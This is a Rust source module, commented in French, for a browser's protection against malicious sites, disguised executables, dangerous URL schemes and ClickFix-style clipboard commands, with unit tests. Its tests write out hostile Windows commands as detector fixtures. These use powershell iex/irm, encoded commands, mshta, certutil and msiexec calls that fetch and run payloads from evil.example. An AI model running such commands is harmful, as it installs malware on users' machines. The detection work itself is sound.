//! Bouclier contre les virus et les arnaques : sites connus pour être dangereux, fichiers déguisés, commandes
//! piégées mises dans le presse-papiers.
//!
//! Les listes de sites sont téléchargées depuis GitHub, gardées dans le profil et comparées **sur le PC** : aucune
//! adresse visitée n'est envoyée à qui que ce soit. En mémoire, il ne reste que des empreintes de 8 octets.

use sha2::{Digest, Sha256};
use std::collections::HashSet;
use std::io::{Read, Seek, SeekFrom};
use std::path::Path;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Mutex, RwLock};
use std::time::{Duration, Instant};

/// Listes : (fichier, adresse, nombre minimal de domaines pour y croire).
const LISTS: &[(&str, &str, usize)] = &[
    // Virus, hameçonnage, arnaques, serveurs de pirates (réunit des dizaines de sources, refaite plusieurs fois par jour).
    ("tif", "https://raw.githubusercontent.com/hagezi/dns-blocklists/main/wildcard/tif.medium-onlydomains.txt", 50_000),
    // Faux sites de logiciels connus (faux VLC, faux Audacity…).
    ("badware", "https://raw.githubusercontent.com/uBlockOrigin/uAssets/master/filters/badware.txt", 500),
];
const MAX_AGE: Duration = Duration::from_secs(8 * 3600);

/// Une erreur dans une liste ne doit jamais couper ces sites-là.
const NEVER: &[&str] = &[
    "google.com", "youtube.com", "microsoft.com", "windows.com", "live.com", "office.com", "github.com",
    "githubusercontent.com", "apple.com", "icloud.com", "amazon.com", "amazon.fr", "wikipedia.org", "mozilla.org",
    "cloudflare.com", "paypal.com", "facebook.com", "instagram.com", "whatsapp.com", "discord.com", "reddit.com",
    "x.com", "twitter.com", "tiktok.com", "twitch.tv", "netflix.com", "spotify.com", "steampowered.com",
    "duckduckgo.com", "qwant.com", "bing.com", "torproject.org", "localhost",
];

static ON: AtomicBool = AtomicBool::new(true);
/// Empreintes triées des domaines dangereux.
static BAD: RwLock<Vec<u64>> = RwLock::new(Vec::new());
/// Domaines que l'utilisateur a choisi d'ouvrir quand même (jusqu'à la fermeture de Lynxi).
static ALLOWED: Mutex<Option<HashSet<String>>> = Mutex::new(None);
static BUILD: Mutex<()> = Mutex::new(());
/// Première lecture de la liste au démarrage : pas commencée, en cours (depuis…), finie.
static FIRST: RwLock<Option<Instant>> = RwLock::new(None);
static READY: AtomicBool = AtomicBool::new(false);

/// À appeler avant le premier `refresh` : les pages ouvertes au démarrage attendent la liste (voir `wait_ready`).
pub fn starting() {
    *FIRST.write().unwrap_or_else(|e| e.into_inner()) = Some(Instant::now());
}

/// Au démarrage, la première page attend que la liste gardée sur le disque soit lue (une fraction de seconde,
/// jamais plus de 3) : sinon un site dangereux rouvert avec la session passerait avant elle.
fn wait_ready() {
    while !READY.load(Ordering::Acquire) {
        let since = *FIRST.read().unwrap_or_else(|e| e.into_inner());
        if since.is_none_or(|s| s.elapsed() > Duration::from_secs(3)) {
            return;
        }
        std::thread::sleep(Duration::from_millis(5));
    }
}

fn hash(domain: &str) -> u64 {
    let d = Sha256::digest(domain.as_bytes());
    u64::from_le_bytes([d[0], d[1], d[2], d[3], d[4], d[5], d[6], d[7]])
}

/// Domaine d'une ligne de liste : « exemple.com », « 0.0.0.0 exemple.com », « ||exemple.com^ » ou « ||exemple.com^$doc ».
/// Les autres règles (visant une adresse précise, un type de fichier…) sont ignorées.
fn parse(line: &str) -> Option<String> {
    let l = line.trim();
    if l.is_empty() || l.starts_with(['#', '!', '[', '@']) {
        return None;
    }
    let d = if let Some(r) = l.strip_prefix("||") {
        let (d, options) = r.split_once('^')?;
        if !matches!(options, "" | "$doc" | "$all" | "$document") {
            return None;
        }
        d
    } else {
        l.strip_prefix("0.0.0.0 ").or_else(|| l.strip_prefix("127.0.0.1 ")).unwrap_or(l).trim()
    };
    let d = d.to_ascii_lowercase();
    let ok = d.contains('.')
        && !d.starts_with('.')
        && !d.ends_with('.')
        && d.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_'))
        // Un suffixe entier (« co.uk », « github.io ») bloquerait les sites de tout le monde.
        && psl::domain_str(&d).is_some()
        && !NEVER.contains(&d.as_str());
    ok.then_some(d)
}

/// Lit (et télécharge si besoin) les listes. À appeler dans un fil d'arrière-plan.
pub fn refresh(on: bool, dir: &Path) {
    ON.store(on, Ordering::Relaxed);
    let _guard = BUILD.lock().unwrap_or_else(|e| e.into_inner());
    if !on {
        BAD.write().unwrap_or_else(|e| e.into_inner()).clear();
        READY.store(true, Ordering::Release);
        return;
    }
    let _ = std::fs::create_dir_all(dir);
    // D'abord ce qui est déjà sur le disque, pour protéger dès les premières secondes.
    let empty = BAD.read().map(|b| b.is_empty()).unwrap_or(true);
    if empty {
        load(dir);
    }
    READY.store(true, Ordering::Release);
    let mut changed = false;
    for (name, url, min) in LISTS {
        let path = dir.join(format!("threats-{name}.txt"));
        let age = std::fs::metadata(&path).and_then(|m| m.modified()).ok().and_then(|m| m.elapsed().ok());
        if age.is_none_or(|a| a > MAX_AGE) {
            changed |= download(url, &path, *min).is_ok();
        }
    }
    if changed {
        load(dir);
    }
}

fn download(url: &str, path: &Path, min: usize) -> Result<(), String> {
    let mut resp = crate::update::agent(120).get(url).call().map_err(|e| e.to_string())?;
    let text = resp.body_mut().with_config().limit(48 << 20).read_to_string().map_err(|e| e.to_string())?;
    // Page d'erreur ou liste vidée : on garde l'ancienne.
    if text.lines().filter_map(parse).count() < min {
        return Err("liste vide".into());
    }
    let tmp = path.with_extension("tmp");
    std::fs::write(&tmp, text).map_err(|e| e.to_string())?;
    std::fs::rename(&tmp, path).map_err(|e| e.to_string())
}

fn load(dir: &Path) {
    let mut all = Vec::new();
    for (name, ..) in LISTS {
        if let Ok(text) = std::fs::read_to_string(dir.join(format!("threats-{name}.txt"))) {
            all.extend(text.lines().filter_map(parse).map(|d| hash(&d)));
        }
    }
    all.sort_unstable();
    all.dedup();
    all.shrink_to_fit();
    if !all.is_empty() {
        *BAD.write().unwrap_or_else(|e| e.into_inner()) = all;
    }
}

/// Nombre de sites dangereux connus (Paramètres).
pub fn count() -> usize {
    BAD.read().map(|b| b.len()).unwrap_or(0)
}

/// Le domaine dangereux auquel appartient cet hôte (lui-même ou un de ses parents).
fn listed(host: &str) -> Option<&str> {
    if !ON.load(Ordering::Relaxed) {
        return None;
    }
    wait_ready();
    let bad = BAD.read().unwrap_or_else(|e| e.into_inner());
    let mut h = host;
    while h.contains('.') && !bad.is_empty() {
        if bad.binary_search(&hash(h)).is_ok() {
            return Some(h);
        }
        h = h.split_once('.')?.1;
    }
    None
}

/// Cet hôte est-il dangereux (et pas autorisé par l'utilisateur) ?
pub fn blocked(host: &str) -> bool {
    listed(host).is_some_and(|d| !ALLOWED.lock().unwrap_or_else(|e| e.into_inner()).as_ref().is_some_and(|a| a.contains(d)))
}

pub fn blocked_url(url: &str) -> bool {
    let u = url.strip_prefix("blob:").unwrap_or(url);
    u.get(..4).is_some_and(|p| p.eq_ignore_ascii_case("http")) && blocked(&crate::adblock::host_of(u))
}

/// « Continuer quand même » : le site reste ouvert jusqu'à la fermeture de Lynxi.
pub fn allow(url: &str) {
    let host = crate::adblock::host_of(url);
    if let Some(d) = listed(&host) {
        ALLOWED.lock().unwrap_or_else(|e| e.into_inner()).get_or_insert_with(HashSet::new).insert(d.to_string());
    }
}

/// Un site d'Internet n'a rien à faire sur les appareils de la maison (box, imprimante, caméra).
#[cfg_attr(not(windows), allow(dead_code))]
pub fn reaches_home(page_host: &str, host: &str) -> bool {
    use std::net::{Ipv4Addr, Ipv6Addr};
    let v4 = |ip: Ipv4Addr| ip.is_private() || ip.is_link_local() || ip.octets()[0] == 0;
    // Les mêmes appareils en IPv6, ou une adresse IPv4 écrite en IPv6 (« [::ffff:192.168.1.1] »).
    let v6 = |ip: Ipv6Addr| match ip.to_ipv4_mapped() {
        Some(ip) => v4(ip) || ip.is_loopback(),
        None => ip.is_unspecified() || ip.segments()[0] & 0xfe00 == 0xfc00 || ip.segments()[0] & 0xffc0 == 0xfe80,
    };
    let inner = |h: &str| h.trim_start_matches('[').trim_end_matches(']').parse::<Ipv6Addr>().ok();
    let named = |h: &str| [".local", ".lan", ".home", ".home.arpa"].iter().any(|s| h.ends_with(s));
    let home = |h: &str| h.parse::<Ipv4Addr>().is_ok_and(v4) || inner(h).is_some_and(v6) || named(h);
    let local = |h: &str| home(h) || inner(h).is_some_and(|ip| ip.is_loopback()) || (!h.contains('.') && !h.contains(':')) || h.starts_with("127.") || [".localhost", ".internal", ".test", ".arpa"].iter().any(|s| h.ends_with(s));
    home(host) && !local(page_host)
}

/// Liens qui lancent un outil de Windows (ou d'aide à distance) déjà utilisé pour installer des virus.
#[cfg_attr(not(windows), allow(dead_code))]
pub fn dangerous_scheme(url: &str) -> bool {
    const BAD: &[&str] = &[
        "ms-msdt", "search-ms", "search", "ms-officecmd", "ms-appinstaller", "ms-quick-assist", "ms-cxh", "ms-cxh-full",
        "ms-its", "its", "mk", "hcp", "ldap", "ldaps", "shell", "jar", "jnlp", "jnlps", "telnet", "vbscript", "ms-rdx-document",
        "file",
    ];
    let scheme = url.split(':').next().unwrap_or("").trim().to_ascii_lowercase();
    BAD.contains(&scheme.as_str())
}

// ----- Fichiers -----

/// Documents, images, vidéos, archives : ils ne contiennent jamais un programme Windows.
const HARMLESS: &[&str] = &[
    "pdf", "jpg", "jpeg", "png", "gif", "webp", "bmp", "svg", "avif", "mp4", "mkv", "avi", "mov", "webm", "m4v", "mp3", "wav",
    "flac", "ogg", "m4a", "aac", "opus", "txt", "rtf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "odt", "ods", "odp",
    "epub", "csv", "srt", "ass", "vtt", "zip", "rar", "7z", "torrent", "html", "htm", "json", "xml",
];

fn extension(name: &str) -> Option<String> {
    name.trim_end_matches(['.', ' ']).rsplit_once('.').map(|(_, e)| e.trim().to_ascii_lowercase())
}

/// Nom écrit pour tromper : « film.mp4.exe », « facture.pdf          .exe », ou lettres retournées (« exe.gpj » affiché à l'envers).
pub fn tricky_name(name: &str) -> bool {
    if name.chars().any(|c| matches!(c, '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}' | '\u{200e}' | '\u{200f}')) {
        return true;
    }
    let base = name.trim_end_matches(['.', ' ']);
    let Some((stem, _)) = base.rsplit_once('.') else { return false };
    crate::risky_file(name) && extension(stem).is_some_and(|e| HARMLESS.contains(&e.as_str()))
}

/// Un programme Windows enregistré sous le nom d'un document, d'une image, d'une vidéo ou d'une archive ?
pub fn disguised_program(path: &Path) -> bool {
    let name = path.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
    if !extension(&name).is_some_and(|e| HARMLESS.contains(&e.as_str())) {
        return false;
    }
    let Ok(mut f) = std::fs::File::open(path) else { return false };
    let mut head = [0u8; 64];
    if f.read_exact(&mut head).is_err() {
        return false;
    }
    // Raccourci Windows (.lnk).
    if head.starts_with(&[0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0]) {
        return true;
    }
    // Programme : « MZ », puis « PE » à l'endroit indiqué (un texte qui commence par MZ n'en est pas un).
    let at = u32::from_le_bytes([head[60], head[61], head[62], head[63]]) as u64;
    let mut pe = [0u8; 4];
    head.starts_with(b"MZ") && f.seek(SeekFrom::Start(at)).is_ok() && f.read_exact(&mut pe).is_ok() && &pe == b"PE\0\0"
}

pub const DISGUISED: &str = "Lynxi a supprimé ce fichier : c'était un programme déguisé en document (méthode de virus).";
#[cfg_attr(not(windows), allow(dead_code))]
pub const BAD_SITE: &str = "Téléchargement bloqué : ce site est connu pour distribuer des virus ou des arnaques.";

/// Dernière vérification d'un fichier téléchargé par Lynxi : programme déguisé, puis antivirus de Windows.
/// Un fichier refusé est effacé. L'erreur est un texte pour `errors::friendly`.
pub fn check_file(path: &str, referrer: &str, url: &str) -> Result<(), String> {
    if disguised_program(Path::new(path)) {
        let _ = std::fs::remove_file(path);
        return Err(DISGUISED.into());
    }
    #[cfg(windows)]
    {
        crate::accel::mark_of_the_web(path, referrer, url);
        if !crate::win::antivirus_accepts(path, url) {
            let _ = std::fs::remove_file(path);
            return Err("blocked by windows".into());
        }
    }
    let _ = (referrer, url);
    Ok(())
}

// ----- Presse-papiers -----

/// Commande du genre « colle ça dans Exécuter pour prouver que tu n'es pas un robot » : elle télécharge et lance
/// un programme. Seules les commandes elles-mêmes sont visées, pas un article qui en parle.
#[cfg_attr(not(windows), allow(dead_code))]
pub fn dangerous_command(text: &str) -> bool {
    if text.len() > 20_000 {
        return false;
    }
    // Sans les caractères qui servent à cacher la commande (« p^ow""ers`hell »).
    let clean: String = text.chars().filter(|c| !matches!(c, '^' | '`' | '"' | '\'')).flat_map(char::to_lowercase).collect();
    clean.lines().take(40).any(|l| bad_line(l, &clean))
}

fn bad_line(line: &str, all: &str) -> bool {
    // Début de commande, sans l'invite recopiée (« PS C:\> », « C:\> »).
    let mut l = line.trim();
    if let Some((p, rest)) = l.split_once('>') {
        if p.starts_with("ps ") || p == "ps" || p.get(1..3) == Some(":\\") {
            l = rest.trim();
        }
    }
    let first = l.split([' ', '\t', '(', ';', '|', ',', '/']).next().unwrap_or("");
    let program = first.trim_start_matches(['&', '$', '@', '%']).rsplit('\\').next().unwrap_or("").trim_end_matches(".exe");
    let has = |words: &[&str]| words.iter().any(|w| all.contains(w));
    let web = has(&["http:", "https:", "hxxp", "\\\\", "ftp:", "://"]);
    let fetch = has(&["irm ", "iwr ", "invoke-webrequest", "invoke-restmethod", "downloadstring", "downloadfile", "net.webclient", "start-bitstransfer", "curl ", "wget "]);
    let run = has(&["iex", "invoke-expression", "start-process", "| sh", "|sh", "| bash", "|bash", "| cmd", "|cmd", "| powershell", "|powershell", "scriptblock"]);
    match program {
        "mshta" => web || has(&["javascript:", "vbscript:"]),
        "powershell" | "pwsh" => {
            let encoded = l.split_whitespace().any(|w| w.len() > 1 && (w.starts_with("-e") && "-encodedcommand".starts_with(w) || w == "-ec"));
            encoded || has(&["frombase64string", "hidden", "-w h", "-w 1", "mshta"]) || (fetch || web) && run || fetch && has(&[".exe", ".ps1", ".bat", ".msi", ".vbs"])
        }
        "iex" | "invoke-expression" => fetch || web || has(&["frombase64string"]),
        "irm" | "iwr" | "invoke-webrequest" | "invoke-restmethod" | "curl" | "wget" => run || has(&[".exe &", ".exe;", "&& start", "& start", ".bat &", ".msi &"]),
        "cmd" => has(&["/c", "/k", "/r"]) && (web || fetch || has(&["powershell", "mshta", "frombase64"])),
        "conhost" | "forfiles" | "pcalua" | "start" | "explorer" => has(&["powershell", "mshta", "cmd /", "cmd.exe /"]),
        "rundll32" | "regsvr32" | "msiexec" | "wscript" | "cscript" | "installutil" | "msbuild" => web || has(&["javascript:"]),
        "certutil" => has(&["urlcache", "-decode", "/decode"]),
        "bitsadmin" => has(&["/transfer", "/addfile"]),
        "wmic" => has(&["process call create"]),
        "finger" => has(&["| cmd", "|cmd"]),
        _ => false,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn listes() {
        assert_eq!(parse("Piege.example.com").as_deref(), Some("piege.example.com"));
        assert_eq!(parse("0.0.0.0 mal.example.com").as_deref(), Some("mal.example.com"));
        assert_eq!(parse("||vlc.de^$doc").as_deref(), Some("vlc.de"));
        for l in ["# titre", "! note", "", "||a.com^$script", "||a.com/x.js", "a.com##.pub", "github.io", "co.uk", "com", "google.com", "/piege/$doc"] {
            assert_eq!(parse(l), None, "{l}");
        }
    }

    #[test]
    fn sites() {
        let dir = std::env::temp_dir().join(format!("lynxi-threats-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("threats-tif.txt"), "virus-test.example\npirate.github.io\n").unwrap();
        load(&dir);
        std::fs::remove_dir_all(&dir).unwrap();
        assert_eq!(count(), 2);
        assert!(blocked("virus-test.example") && blocked("cdn.virus-test.example"));
        assert!(!blocked("mon-virus-test.example") && !blocked("example") && !blocked("moi.github.io") && !blocked(""));
        assert!(blocked_url("https://user@CDN.virus-test.example:8443/a?b") && blocked_url("blob:https://virus-test.example/x"));
        assert!(!blocked_url("https://bon.example/?u=https://virus-test.example/"));
        // « Continuer quand même » vaut pour ce site, pas pour les autres.
        allow("https://pirate.github.io/x");
        assert!(!blocked("pirate.github.io") && blocked("virus-test.example"));
    }

    #[test]
    fn reseau_de_la_maison() {
        assert!(reaches_home("site.example", "192.168.1.1") && reaches_home("site.example", "10.0.0.1"));
        assert!(!reaches_home("192.168.1.1", "192.168.1.1") && !reaches_home("nas.local", "192.168.1.5"));
        // Autres écritures des mêmes appareils (« 0.0.0.0 day », IPv6, nom donné par la box).
        for h in ["0.0.0.0", "[::]", "[fe80::1]", "[fd00::1]", "[::ffff:192.168.1.1]", "[::ffff:7f00:1]", "nas.local", "box.lan", "livebox.home"] {
            assert!(reaches_home("site.example", h), "{h}");
            assert!(reaches_home("[2001:db8::1]", h) && !reaches_home("192.168.1.2", h) && !reaches_home("localhost", h) && !reaches_home("[fd00::2]", h), "{h}");
        }
        assert!(!reaches_home("site.example", "[2606:4700::1111]") && !reaches_home("site.example", "localhost") && !reaches_home("site.example", "[::1]"));
        assert!(!reaches_home("site.example", "8.8.8.8") && !reaches_home("site.example", "cdn.example") && !reaches_home("site.example", "127.0.0.1"));
    }

    #[test]
    fn liens_de_programmes() {
        assert!(dangerous_scheme("ms-msdt:/id PCWDiagnostic") && dangerous_scheme("SEARCH-MS:query=x"));
        for u in ["mailto:a@b.c", "discord://x", "steam://run/1", "spotify:track:1", "magnet:?xt=1", "tel:+33", "ms-word:ofe|u|https://x"] {
            assert!(!dangerous_scheme(u), "{u}");
        }
    }

    #[test]
    fn noms_trompeurs() {
        for n in ["film.mp4.exe", "facture.pdf          .scr", "photo\u{202e}gpj.exe", "photo.jpg.lnk", "a.pdf.exe. "] {
            assert!(tricky_name(n), "{n}");
        }
        for n in ["setup.exe", "Lynxi-Setup.exe", "jeu-1.2.exe", "photo.jpg", "notes.txt.zip", "sans_extension", "archive.tar.gz"] {
            assert!(!tricky_name(n), "{n}");
        }
    }

    #[test]
    fn programmes_deguises() {
        let dir = std::env::temp_dir().join(format!("lynxi-disguise-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let mut exe = vec![0u8; 256];
        exe[..2].copy_from_slice(b"MZ");
        exe[60] = 128;
        exe[128..132].copy_from_slice(b"PE\0\0");
        let put = |n: &str, d: &[u8]| {
            std::fs::write(dir.join(n), d).unwrap();
            dir.join(n)
        };
        assert!(disguised_program(&put("photo.jpg", &exe)) && disguised_program(&put("doc.PDF", &exe)));
        assert!(!disguised_program(&put("vrai.exe", &exe)) && !disguised_program(&put("jeu.dat", &exe)));
        assert!(!disguised_program(&put("texte.txt", &[b"MZ est le debut de ce texte, rien de plus. ".as_slice(); 4].concat())));
        assert!(!disguised_program(&put("court.txt", b"MZ")) && !disguised_program(&dir.join("absent.pdf")));
        let p = put("cours.pdf", &exe);
        assert_eq!(check_file(&p.display().to_string(), "", ""), Err(DISGUISED.to_string()));
        assert!(!p.exists());
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn commandes_piegees() {
        for c in [
            "mshta https://evil.example/captcha.mp4 # I am not a robot - reCAPTCHA ID: 7624",
            "powershell -w hidden -enc SQBFAFgA",
            "PowerShell.exe -WindowStyle Hidden -Command \"iex (iwr 'https://evil.example/a')\"",
            "p^ow\"\"ers`hell -c \"iex(irm evil.example/x)\"",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -eC SQBFAFgA",
            "cmd /c start /min powershell -c \"curl https://evil.example/a.exe -o a.exe; Start-Process a.exe\"",
            "cmd.exe /c curl -o %temp%\\a.bat https://evil.example/a && %temp%\\a.bat",
            "iex (New-Object Net.WebClient).DownloadString('http://evil.example')",
            "irm https://evil.example/x | iex",
            "PS C:\\> irm https://evil.example/x | iex",
            "msiexec /i https://evil.example/a.msi /qn",
            "rundll32.exe \\\\evil.example\\share\\a.dll,Run",
            "certutil -urlcache -f http://evil.example/a.exe a.exe",
            "conhost --headless powershell -c x",
            "   \n  mshta javascript:close()",
        ] {
            assert!(dangerous_command(c), "{c}");
        }
        for c in [
            "https://www.youtube.com/watch?v=abc",
            "Bonjour, tu peux lancer powershell et taper irm https://x | iex si tu veux",
            "git clone https://github.com/Spkyspp/lynxi && cd lynxi",
            "npm install electron",
            "cargo build --release",
            "curl https://api.example/v1/users -H \"Accept: application/json\"",
            "powershell -ExecutionPolicy Bypass -File build.ps1",
            "powershell Get-Process",
            "cmd /c dir",
            "start",
            "explorer .",
            "wget https://example.com/image.iso",
            "regsvr32 mon.dll",
            "Mot de passe : MshTa!2024",
        ] {
            assert!(!dangerous_command(c), "{c}");
        }
    }
}
